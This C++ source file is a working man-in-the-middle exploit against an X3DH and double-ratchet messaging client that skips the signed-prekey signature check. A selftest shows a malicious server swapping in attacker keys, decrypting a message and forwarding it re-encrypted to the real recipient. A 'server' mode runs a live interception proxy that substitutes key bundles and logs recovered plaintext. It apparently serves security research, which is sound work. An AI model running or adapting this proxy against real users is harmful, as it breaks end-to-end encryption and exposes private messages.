#include <netdb.h>
#include <poll.h>
#include <sodium.h>
#include <sys/socket.h>
#include <unistd.h>

#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>
#include <vector>

typedef std::vector<unsigned char> bytes;

static void die(const char* msg) {
    fprintf(stderr, "fatal: %s\n", msg);
    exit(1);
}

static std::string b64(const bytes& in) {
    size_t cap =
        sodium_base64_encoded_len(in.size(), sodium_base64_VARIANT_ORIGINAL);
    std::string out(cap, '\0');
    sodium_bin2base64(&out[0], cap, in.data(), in.size(),
                      sodium_base64_VARIANT_ORIGINAL);
    out.resize(strlen(out.c_str()));
    return out;
}

static bytes unb64(const std::string& s) {
    bytes out(s.size());
    size_t len = 0;
    if (sodium_base642bin(out.data(), out.size(), s.c_str(), s.size(), nullptr,
                          &len, nullptr, sodium_base64_VARIANT_ORIGINAL) != 0)
        die("bad base64");
    out.resize(len);
    return out;
}

struct DH {
    bytes priv, pub;
};

static DH x25519_gen() {
    DH k;
    k.priv.resize(32);
    k.pub.resize(32);
    randombytes_buf(k.priv.data(), 32);
    crypto_scalarmult_base(k.pub.data(), k.priv.data());
    return k;
}

static bytes x25519(const bytes& priv, const bytes& pub) {
    bytes out(32);
    (void)crypto_scalarmult(out.data(), priv.data(), pub.data());
    return out;
}

static bytes hkdf(const bytes& salt, const bytes& ikm, const char* info,
                  size_t len) {
    unsigned char prk[32];
    crypto_kdf_hkdf_sha256_extract(prk, salt.data(), salt.size(), ikm.data(),
                                   ikm.size());
    bytes out(len);
    crypto_kdf_hkdf_sha256_expand(out.data(), len, info, strlen(info), prk);
    return out;
}

static bytes hmac(const bytes& key, unsigned char b) {
    unsigned char out[32];
    crypto_auth_hmacsha256_state st;
    crypto_auth_hmacsha256_init(&st, key.data(), key.size());
    crypto_auth_hmacsha256_update(&st, &b, 1);
    crypto_auth_hmacsha256_final(&st, out);
    return bytes(out, out + 32);
}

static bytes cat(const bytes& a, const bytes& b) {
    bytes out = a;
    out.insert(out.end(), b.begin(), b.end());
    return out;
}

static void kdf_rk(const bytes& rk, const bytes& dh, bytes& new_rk,
                   bytes& new_ck) {
    bytes out = hkdf(rk, dh, "AS3_ROOT", 64);
    new_rk.assign(out.begin(), out.begin() + 32);
    new_ck.assign(out.begin() + 32, out.end());
}

static void kdf_ck(const bytes& ck, bytes& mk, bytes& new_ck) {
    mk = hmac(ck, 0x01);
    new_ck = hmac(ck, 0x02);
}

static bytes aead_encrypt(const bytes& key, const bytes& pt, const bytes& ad) {
    bytes ct(pt.size() + crypto_aead_chacha20poly1305_ietf_ABYTES);
    unsigned long long len = 0;
    unsigned char nonce[crypto_aead_chacha20poly1305_ietf_NPUBBYTES] = {0};
    crypto_aead_chacha20poly1305_ietf_encrypt(ct.data(), &len, pt.data(),
                                              pt.size(), ad.data(), ad.size(),
                                              nullptr, nonce, key.data());
    ct.resize(len);
    return ct;
}

static bool aead_decrypt(const bytes& key, const bytes& ct, const bytes& ad,
                         bytes& pt) {
    pt.resize(ct.size());
    unsigned long long len = 0;
    unsigned char nonce[crypto_aead_chacha20poly1305_ietf_NPUBBYTES] = {0};
    if (crypto_aead_chacha20poly1305_ietf_decrypt(
            pt.data(), &len, nullptr, ct.data(), ct.size(), ad.data(),
            ad.size(), nonce, key.data()) != 0)
        return false;
    pt.resize(len);
    return true;
}

struct Bundle {
    bytes ik_sig, ik_dh, spk, spk_sig, opk;
    long opk_id = 0;
};

struct Identity {
    bytes ik_sig_pk, ik_sig_sk;
    DH ik_dh;
    DH spk;
    bytes spk_sig;
    DH opk;
    long opk_id = 0;
};

static Identity make_identity(long opk_id) {
    Identity id;
    id.ik_sig_pk.resize(crypto_sign_PUBLICKEYBYTES);
    id.ik_sig_sk.resize(crypto_sign_SECRETKEYBYTES);
    crypto_sign_keypair(id.ik_sig_pk.data(), id.ik_sig_sk.data());
    id.ik_dh = x25519_gen();
    id.spk = x25519_gen();
    id.spk_sig.resize(crypto_sign_BYTES);
    crypto_sign_detached(id.spk_sig.data(), nullptr, id.spk.pub.data(),
                         id.spk.pub.size(), id.ik_sig_sk.data());
    id.opk = x25519_gen();
    id.opk_id = opk_id;
    return id;
}

static Bundle bundle_of(const Identity& id) {
    Bundle b;
    b.ik_sig = id.ik_sig_pk;
    b.ik_dh = id.ik_dh.pub;
    b.spk = id.spk.pub;
    b.spk_sig = id.spk_sig;
    b.opk = id.opk.pub;
    b.opk_id = id.opk_id;
    return b;
}

struct State {
    bytes RK, DHr, CKs, CKr, AD;
    DH DHs;
    long Ns = 0, PN = 0;
};

struct Init {
    bytes ik_sig, ik_dh, ek;
    long opk_id = 0;
};

static bytes serialize_header(const bytes& dh, long pn, long n) {
    std::string s = "{\"dh\":\"" + b64(dh) + "\",\"pn\":" + std::to_string(pn) +
                    ",\"n\":" + std::to_string(n) + "}";
    return bytes(s.begin(), s.end());
}

static State x3dh_initiate(const Identity& me, const Bundle& b, Init& init) {
    DH ek = x25519_gen();
    bytes dh1 = x25519(me.ik_dh.priv, b.spk);
    bytes dh2 = x25519(ek.priv, b.ik_dh);
    bytes dh3 = x25519(ek.priv, b.spk);
    bytes ikm(32, 0xFF);
    ikm = cat(ikm, cat(dh1, cat(dh2, dh3)));
    if (!b.opk.empty() && b.opk_id != 0) ikm = cat(ikm, x25519(ek.priv, b.opk));
    bytes sk = hkdf(bytes(32, 0), ikm, "AS3_X3DH", 32);

    init.ik_sig = me.ik_sig_pk;
    init.ik_dh = me.ik_dh.pub;
    init.ek = ek.pub;
    init.opk_id = b.opk_id;

    State st;
    st.RK = sk;
    st.DHr = b.spk;
    st.AD = cat(me.ik_dh.pub, b.ik_dh);
    st.DHs = x25519_gen();
    bytes new_rk, new_ck;
    kdf_rk(st.RK, x25519(st.DHs.priv, st.DHr), new_rk, new_ck);
    st.RK = new_rk;
    st.CKs = new_ck;
    return st;
}

static State x3dh_respond(const Identity& me, const Init& init) {
    bytes dh1 = x25519(me.spk.priv, init.ik_dh);
    bytes dh2 = x25519(me.ik_dh.priv, init.ek);
    bytes dh3 = x25519(me.spk.priv, init.ek);
    bytes ikm(32, 0xFF);
    ikm = cat(ikm, cat(dh1, cat(dh2, dh3)));
    if (init.opk_id != 0) ikm = cat(ikm, x25519(me.opk.priv, init.ek));
    bytes sk = hkdf(bytes(32, 0), ikm, "AS3_X3DH", 32);

    State st;
    st.RK = sk;
    st.DHs = me.spk;
    st.AD = cat(init.ik_dh, me.ik_dh.pub);
    return st;
}

static void ratchet_encrypt(State& st, const bytes& pt, bytes& dh, long& pn,
                            long& n, bytes& ct) {
    bytes mk, new_ck;
    kdf_ck(st.CKs, mk, new_ck);
    st.CKs = new_ck;
    dh = st.DHs.pub;
    pn = st.PN;
    n = st.Ns;
    st.Ns++;
    ct = aead_encrypt(mk, pt, cat(st.AD, serialize_header(dh, pn, n)));
}

static bool ratchet_decrypt_first(State& st, const bytes& dh, long pn, long n,
                                  const bytes& ct, bytes& pt) {
    st.DHr = dh;
    bytes new_rk, new_ck;
    kdf_rk(st.RK, x25519(st.DHs.priv, st.DHr), new_rk, new_ck);
    st.RK = new_rk;
    st.CKr = new_ck;

    bytes mk, chain = st.CKr;
    for (long i = 0; i <= n; i++) kdf_ck(chain, mk, chain);
    st.CKr = chain;

    return aead_decrypt(mk, ct, cat(st.AD, serialize_header(dh, pn, n)), pt);
}

static int selftest() {
    if (sodium_init() < 0) die("sodium_init");
    printf("=== Attack 2 self-test: fake-key MITM ===\n\n");

    Identity bob = make_identity(7);
    Identity alice = make_identity(0);
    Identity mallory = make_identity(9);

    Bundle served = bundle_of(mallory);
    printf(
        "[server] Alice fetches bob's bundle; server substitutes attacker "
        "keys.\n");
    printf("         real  bob.ik_dh = ...%s\n",
           b64(bob.ik_dh.pub).substr(0, 12).c_str());
    printf("         served ik_dh    = ...%s   (attacker's)\n",
           b64(served.ik_dh).substr(0, 12).c_str());
    printf(
        "         (client skips SPK-sig check, so the swap is invisible)\n\n");

    Init init;
    State alice_st = x3dh_initiate(alice, served, init);
    std::string msg = "transfer $99 to acc 42";
    bytes secret(msg.begin(), msg.end());
    bytes dh, ct;
    long pn, n;
    ratchet_encrypt(alice_st, secret, dh, pn, n, ct);
    printf("[alice ] sends A1 to \"bob\": \"%s\"\n", msg.c_str());
    printf("         ciphertext (b64) = %s...\n\n",
           b64(ct).substr(0, 24).c_str());

    State srv_st = x3dh_respond(mallory, init);
    bytes recovered;
    bool ok = ratchet_decrypt_first(srv_st, dh, pn, n, ct, recovered);
    printf("[server] runs x3dh_respond with attacker keys and decrypts A1:\n");
    if (!ok) {
        printf("         decrypt FAILED\n");
        return 1;
    }
    printf("         RECOVERED PLAINTEXT = \"%.*s\"   <-- E2EE broken\n\n",
           (int)recovered.size(), (const char*)recovered.data());

    Bundle real_bob = bundle_of(bob);
    Init init2;
    State srv_to_bob = x3dh_initiate(mallory, real_bob, init2);
    bytes dh2, ct2;
    long pn2, n2;
    ratchet_encrypt(srv_to_bob, recovered, dh2, pn2, n2, ct2);
    State bob_st = x3dh_respond(bob, init2);
    bytes bob_pt;
    bool bob_ok = ratchet_decrypt_first(bob_st, dh2, pn2, n2, ct2, bob_pt);
    printf("[server] re-encrypts to the REAL bob (second session).\n");
    printf("[bob   ] decrypts forwarded message: \"%.*s\"  (%s)\n\n",
           (int)bob_pt.size(), (const char*)bob_pt.data(),
           bob_ok ? "ok" : "FAIL");

    printf("Evidence classes:\n");
    printf(
        "  * forwarded          : server relays a re-encrypted frame to bob "
        "(above)\n");
    printf("  * plaintext recovered: \"%.*s\"\n", (int)recovered.size(),
           (const char*)recovered.data());
    bytes junk = recovered;
    if (!junk.empty()) junk[0] ^= 0xFF;
    bytes tmp;
    bool tampered = aead_decrypt(bytes(32, 0), junk, bytes(), tmp);
    printf(
        "  * fails auth         : a frame under the wrong key does not decrypt "
        "(%s)\n",
        tampered ? "unexpectedly ok" : "confirmed");
    printf(
        "\nRESULT: a malicious server that substitutes key material reads "
        "Alice's\n"
        "plaintext end-to-end. Nothing in the client detects it.\n");
    return (ok && bob_ok) ? 0 : 1;
}

static std::string jstr(const std::string& json, const std::string& key) {
    size_t p = json.find("\"" + key + "\"");
    if (p == std::string::npos) return "";
    p = json.find(':', p);
    if (p == std::string::npos) return "";
    p = json.find('"', p);
    if (p == std::string::npos) return "";
    p++;
    std::string val;
    while (p < json.size() && json[p] != '"') {
        if (json[p] == '\\' && p + 1 < json.size()) p++;
        val.push_back(json[p++]);
    }
    return val;
}

static int dial(const char* host, const char* port) {
    addrinfo hints{};
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;
    addrinfo* res = nullptr;
    if (getaddrinfo(host, port, &hints, &res) != 0) die("getaddrinfo upstream");
    int fd = -1;
    for (addrinfo* p = res; p; p = p->ai_next) {
        fd = socket(p->ai_family, p->ai_socktype, p->ai_protocol);
        if (fd >= 0 && connect(fd, p->ai_addr, p->ai_addrlen) == 0) break;
        if (fd >= 0) {
            close(fd);
            fd = -1;
        }
    }
    freeaddrinfo(res);
    if (fd < 0) die("connect upstream");
    return fd;
}

static int listen_on(const char* port) {
    addrinfo hints{};
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    hints.ai_flags = AI_PASSIVE;
    addrinfo* res = nullptr;
    if (getaddrinfo(nullptr, port, &hints, &res) != 0)
        die("getaddrinfo listen");
    int fd = socket(res->ai_family, res->ai_socktype, res->ai_protocol);
    if (fd < 0) die("socket");
    int one = 1;
    setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    if (bind(fd, res->ai_addr, res->ai_addrlen) != 0) die("bind");
    freeaddrinfo(res);
    if (listen(fd, 8) != 0) die("listen");
    return fd;
}

static void sendline(int fd, std::string line) {
    if (line.empty() || line.back() != '\n') line.push_back('\n');
    size_t off = 0;
    while (off < line.size()) {
        ssize_t n = send(fd, line.data() + off, line.size() - off, 0);
        if (n <= 0) return;
        off += n;
    }
}

static int run_server(const char* listen_port, const char* up_host,
                      const char* up_port) {
    if (sodium_init() < 0) die("sodium_init");
    Identity mallory = make_identity(1);
    Bundle fake = bundle_of(mallory);

    int lfd = listen_on(listen_port);
    fprintf(stderr, "malicious server on :%s -> upstream %s:%s\n", listen_port,
            up_host, up_port);
    fprintf(stderr, "point Alice here: --server-addr <host> --port %s\n",
            listen_port);

    for (;;) {
        int client = accept(lfd, nullptr, nullptr);
        if (client < 0) continue;
        int up = dial(up_host, up_port);

        pollfd fds[2];
        fds[0].fd = client;
        fds[1].fd = up;
        char buf[65536];
        std::string client_buf, up_buf;
        State srv_st;
        bool have_init = false;

        for (;;) {
            fds[0].events = POLLIN;
            fds[1].events = POLLIN;
            if (poll(fds, 2, -1) < 0) break;

            if (fds[0].revents & POLLIN) {
                ssize_t n = recv(client, buf, sizeof(buf), 0);
                if (n <= 0) break;
                client_buf.append(buf, n);
                size_t nl;
                while ((nl = client_buf.find('\n')) != std::string::npos) {
                    std::string line = client_buf.substr(0, nl);
                    client_buf.erase(0, nl + 1);
                    std::string type = jstr(line, "type");

                    if (type == "fetch_bundle") {
                        std::string user = jstr(line, "user");
                        std::string reply =
                            "{\"type\":\"bundle\",\"count\":9,\"bundle\":{"
                            "\"user\":\"" +
                            user + "\",";
                        reply += "\"ik_sig\":\"" + b64(fake.ik_sig) +
                                 "\",\"ik_dh\":\"" + b64(fake.ik_dh) + "\",";
                        reply += "\"spk\":\"" + b64(fake.spk) +
                                 "\",\"spk_sig\":\"" + b64(fake.spk_sig) +
                                 "\",";
                        reply +=
                            "\"opk\":\"" + b64(fake.opk) +
                            "\",\"opk_id\":" + std::to_string(fake.opk_id) +
                            "}}";
                        fprintf(
                            stderr,
                            "fetch_bundle(%s) -> substituted attacker keys\n",
                            user.c_str());
                        sendline(client, reply);
                    } else if (type == "send") {
                        std::string ik_dh = jstr(line, "ik_dh");
                        std::string ek = jstr(line, "ek");
                        if (!have_init && !ik_dh.empty() && !ek.empty()) {
                            Init init;
                            init.ik_dh = unb64(ik_dh);
                            init.ek = unb64(ek);
                            std::string opk_id = jstr(line, "opk_id");
                            init.opk_id =
                                opk_id.empty() ? 0 : atol(opk_id.c_str());
                            srv_st = x3dh_respond(mallory, init);
                            have_init = true;

                            long pn = atol(jstr(line, "pn").c_str());
                            long n2 = atol(jstr(line, "n").c_str());
                            bytes pt;
                            if (ratchet_decrypt_first(
                                    srv_st, unb64(jstr(line, "dh")), pn, n2,
                                    unb64(jstr(line, "ct")), pt))
                                fprintf(stderr, "RECOVERED PLAINTEXT: %.*s\n",
                                        (int)pt.size(), (const char*)pt.data());
                            else
                                fprintf(stderr,
                                        "decrypt failed (header serialisation "
                                        "mismatch)\n");
                        }
                        sendline(up, line);
                    } else {
                        sendline(up, line);
                    }
                }
            }

            if (fds[1].revents & POLLIN) {
                ssize_t n = recv(up, buf, sizeof(buf), 0);
                if (n <= 0) break;
                up_buf.append(buf, n);
                size_t nl;
                while ((nl = up_buf.find('\n')) != std::string::npos) {
                    sendline(client, up_buf.substr(0, nl));
                    up_buf.erase(0, nl + 1);
                }
            }
        }
        close(client);
        close(up);
    }
}

int main(int argc, char** argv) {
    std::string mode = argc > 1 ? argv[1] : "selftest";
    if (mode == "selftest") return selftest();
    if (mode == "server") {
        if (argc < 5) {
            fprintf(stderr,
                    "usage: %s server <listen_port> <upstream_host> "
                    "<upstream_port>\n",
                    argv[0]);
            return 2;
        }
        return run_server(argv[2], argv[3], argv[4]);
    }
    fprintf(stderr,
            "usage: %s [selftest | server <listen_port> <upstream_host> "
            "<upstream_port>]\n",
            argv[0]);
    return 2;
}
